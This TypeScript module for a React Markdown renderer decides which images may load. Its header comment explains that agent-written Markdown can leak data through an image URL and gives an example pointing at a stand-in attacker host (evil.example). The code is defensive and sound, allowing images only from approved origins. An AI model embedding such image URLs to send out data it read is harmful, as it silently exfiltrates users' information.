import { defaultUrlTransform } from "react-markdown";

/*
 * What Markdown from agents and people may make the browser fetch on its own. Text an agent
 * writes can carry an image whose URL holds data it read (`![](https://evil.example/?d=…)`), and
 * an image loads with no click. So images load only from places that are ours: this app's
 * origin, the storage service, and `data:` and `blob:` images. Anything else becomes a link the
 * person can choose to open, showing where it goes.
 */

export interface ImagePolicy {
  /** Origins images may load from, such as the app's and the storage service's. */
  origins: readonly string[];
}

export type ImageDecision =
  | { load: true; src: string }
  | { load: false; href: string | null; host: string | null };

const DATA_IMAGE = /^data:image\/(?:png|gif|jpe?g|webp|avif|bmp|x-icon);/i;

function originOf(url: string): string | null {
  try {
    return new URL(url).origin;
  } catch {
    return null;
  }
}

/** The origins of these URLs, skipping any that don't parse. */
export function imageOrigins(urls: ReadonlyArray<string | null | undefined>): string[] {
  const origins = new Set<string>();
  for (const url of urls) {
    const origin = url ? originOf(url) : null;
    if (origin && origin !== "null") origins.add(origin);
  }
  return [...origins];
}

/**
 * Whether an image may load. `base` resolves relative URLs (the app's own address), which then
 * count as same-origin.
 */
export function decideImage(src: string | null | undefined, policy: ImagePolicy, base: string): ImageDecision {
  const raw = (src ?? "").trim();
  if (!raw) return { load: false, href: null, host: null };
  if (DATA_IMAGE.test(raw) || raw.toLowerCase().startsWith("blob:")) return { load: true, src: raw };
  let url: URL;
  try {
    url = new URL(raw, base);
  } catch {
    return { load: false, href: null, host: null };
  }
  if (url.protocol !== "https:" && url.protocol !== "http:") return { load: false, href: null, host: null };
  if (policy.origins.includes(url.origin)) return { load: true, src: url.href };
  return { load: false, href: url.href, host: url.host };
}

/**
 * react-markdown's URL check, widened only for image sources it would otherwise drop (`data:`
 * images and `blob:`), which `decideImage` then judges. Links keep the default: http(s), mail and
 * relative URLs; `javascript:` and the like are removed.
 */
export function markdownUrlTransform(url: string, key: string): string {
  if (key === "src" && (DATA_IMAGE.test(url) || url.toLowerCase().startsWith("blob:"))) return url;
  return defaultUrlTransform(url);
}
